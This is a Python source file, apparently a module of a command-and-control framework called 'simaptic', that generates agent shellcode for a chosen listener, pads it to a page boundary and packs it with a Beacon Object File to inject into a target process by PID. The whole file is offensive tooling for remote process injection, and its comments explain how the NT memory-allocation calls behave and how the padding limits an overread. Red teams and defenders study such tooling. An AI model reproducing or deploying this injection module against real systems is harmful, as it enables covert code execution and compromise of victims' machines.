import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.bof_packer import Packer
from simaptic.server.utils.shellcode_compiler import generate_pic_shellcode


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        listener_name = context.params["Listener"]
        language = context.params["Language"]
        pid = int(context.params["Pid"])

        shellcode = generate_pic_shellcode(context.main_menu, listener_name, language)

        # The BOF uses BeaconDataLength() for shellcode_size, which returns 4+N
        # (the 4-byte Packer length-prefix counts as part of the remaining buffer).
        # NtAllocateVirtualMemory receives &(shellcode_size+1) as an in/out RegionSize
        # and writes back the page-rounded allocation, so NtWriteVirtualMemory ends up
        # using page_size-1 bytes as the count — far more than N.  Padding to
        # (4096k - 5) bytes makes shellcode_size+1 exactly page-aligned, so
        # NtAllocateVirtualMemory writes back the same value and the overread shrinks
        # to 4 bytes, which stays within the same Go/CLR heap object.
        _target = ((len(shellcode) + 5 + 4095) // 4096) * 4096 - 5
        if len(shellcode) < _target:
            shellcode = shellcode + b"\x00" * (_target - len(shellcode))

        bof_data = context.read_source_bytes(context.module.bof.x64)
        b64_bof_data = base64.b64encode(bof_data).decode("utf-8")

        packer = Packer()
        packer.addint(pid)
        packer.addbytes(shellcode)

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=b64_bof_data,
            hex_data=packer.getbuffer_data(),
            beacon_language=context.beacon_language,
            obfuscate=context.obfuscate,
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
